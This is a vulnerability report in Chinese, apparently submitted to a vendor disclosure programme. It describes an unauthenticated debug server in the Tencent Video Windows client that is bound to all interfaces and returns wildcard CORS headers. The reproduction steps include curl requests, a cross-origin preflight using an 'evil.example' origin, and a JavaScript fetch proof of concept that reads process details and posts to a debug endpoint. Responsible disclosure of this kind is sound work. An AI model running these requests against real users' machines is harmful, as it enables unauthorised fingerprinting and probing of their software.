# TV-01 腾讯视频客户端 TVK P2P 调试服务器生产环境默认开启：绑定所有接口、无鉴权、CORS 全通配

- 漏洞类型：PC 客户端漏洞 / 信息泄漏
- 细分类型：客户端软件漏洞 - 本地敏感信息泄露/未授权访问（若无此项，选“内部敏感接口暴露”）
- APP：腾讯视频 Windows 客户端（QQLive）
- 平台：Windows
- 版本：11.189.7537.0
- 危害自评：低危

## 一、漏洞描述

腾讯视频客户端内置的 TVK 下载引擎调试服务器（P2PMonitor，组件 TPDataTransport / DownloadProxy.dll，符号 `tpdlproxy::Debugger`）在生产构建中默认启用，监听所有网络接口（`::`，IPv4/IPv6 双栈），无任何鉴权，并对任意来源返回硬编码的全通配 CORS 头（`Access-Control-Allow-Origin: *`、`Access-Control-Allow-Headers: *`、`Access-Control-Allow-Methods: *`）。

暴露三个面：

1. 无鉴权指纹接口 `GET /process-info`：返回 `{"process":"QQLive.exe","pid":51160,"port":50006}`，泄露进程名、PID 与调试服务器端口。
2. 无鉴权配置端点 `POST /debug-config`：对任意 JSON 无校验地返回 `{"status":"ok"}`（实测 `{"command":"version"}` 及任意 command 值均返回 ok）。该端点同时承载 SSE 调试流（`text/event-stream`，字段含 `debug_info`/`peer_info`/`piece_info`/`stats`/`bit_map`/`key_id`）。
3. 全通配 CORS 预检：任意网站可对上述端点发起跨源读取与 POST（preflight 204 全放行，含 `content-type`）。

服务绑定所有接口，且 Windows 防火墙对“腾讯视频客户端”存在入站放行规则，同网段主机可直接访问，无需浏览器参与。

## 二、复现步骤

1. Windows 安装并运行腾讯视频客户端 11.189.7537.0（登录前后均可复现；后台服务 QQLiveService.exe 驻留时同样复现）。
2. 执行 `Get-NetTCPConnection -State Listen`，可见 QQLive.exe 监听 `::`（本次会话端口 50006；端口动态分配，可通过 `/process-info` 或端口段枚举定位）。
3. 无鉴权指纹：`curl -i http://127.0.0.1:50006/process-info` → `200 OK`，`Access-Control-Allow-Origin: *`，返回进程名/PID/端口。
4. 恶意网页跨源读取（Firefox 直接成功；新版 Chrome 受 Private Network Access 限制，见缓解因素）。任意外部网页执行：

```js
fetch('http://127.0.0.1:50006/process-info')
  .then(r => r.json()).then(console.log)   // {"process":"QQLive.exe","pid":51160,"port":50006}

fetch('http://127.0.0.1:50006/debug-config', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({command: 'version'})
}).then(r => r.json()).then(console.log)   // {"status":"ok"}
```

5. 跨源预检：

```bash
curl -i -X OPTIONS \
  -H "Origin: http://evil.example" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: content-type" \
  http://127.0.0.1:50006/debug-config
```

→ `204 No Content`，`Access-Control-Allow-Origin/Headers/Methods` 均为 `*`。

6. LAN 直达：同网段主机访问 `http://<受害者IP>:50006/process-info` 可正常返回。

## 三、危害

1. 任意网站可对腾讯视频用户做安装指纹（进程名 + PID + 端口），用于后续针对性利用的侦察。
2. 任意网站或同网段主机可向 P2P 下载引擎的调试端点提交无鉴权 JSON 配置（服务端恒返回 ok）；该端点同时承载 SSE 调试流，存在读取引擎内部状态（下载任务的 peer / 分片 / key_id 标识）的可能。
3. 服务绑定所有接口，把仅应本地可用的调试面扩大到整个局域网。

## 四、缓解因素（如实说明）

- 新版 Chrome 的 PNA preflight 会拦截公网页面到 localhost 的读取；Firefox 及未强制 PNA 的场景可完整利用。
- `/process-info` 仅返回进程名/PID/端口，不含账号信息。
- `/debug-config` 对任意 JSON 的 ack 已实证，但具体生效的配置项集合未完全逆向，实际副作用未确认。
- LAN 可达性依赖防火墙放行（本机实测存在“腾讯视频客户端”入站规则）。

## 五、修复建议

1. 生产构建中默认关闭该调试服务器（Debugger / P2PMonitor 仅限内部 debug 构建启用）。
2. 必须保留时：仅绑定 127.0.0.1；增加一次性 token 鉴权；CORS 改为 Origin 白名单；`/debug-config` 增加命令白名单与参数校验。
3. 收敛 `debugger.cpp` 中 HandleConfigRequest 对任意 JSON 直接 ack 的行为。

## 六、证据

| 证据 | 内容 |
|---|---|
| `qqlive/manual-evidence/50006-evidence.txt` | `/process-info` 无鉴权响应；两组恶意网站预检 204 全通配；`POST /debug-config` 返回 `{"status":"ok"}` |
| `qqlive/netstat-snapshot.txt` | `:: 50006 QQLive`，证明全接口绑定 |
| `qqlive/manual-evidence/pac-and-debugconfig.txt` | `/debug-config` 重试证据 |
| AppHunter 任务 605f6eff | 自动扫描 9 请求 / 3 findings（cors_wildcard conf 88%），含完整请求响应与 HTML 报告 |
| 白盒定位 | `DownloadProxy.dll` strings：`tpdlproxy::Debugger::HandleOptionsRequest`、硬编码 `Access-Control-Allow-Origin: *` ×3、SSE 字段 `key_id/piece_info/peer_info`、PDB 路径 `DebugTool/debugger.cpp` |

截图（提交时补齐）：第 3/5/6 步各 1 张；另附 `Get-NetTCPConnection` 显示 `::` 监听 1 张。
人工验证声明：按 TPSA26-03，本单所有步骤均已人工复现。
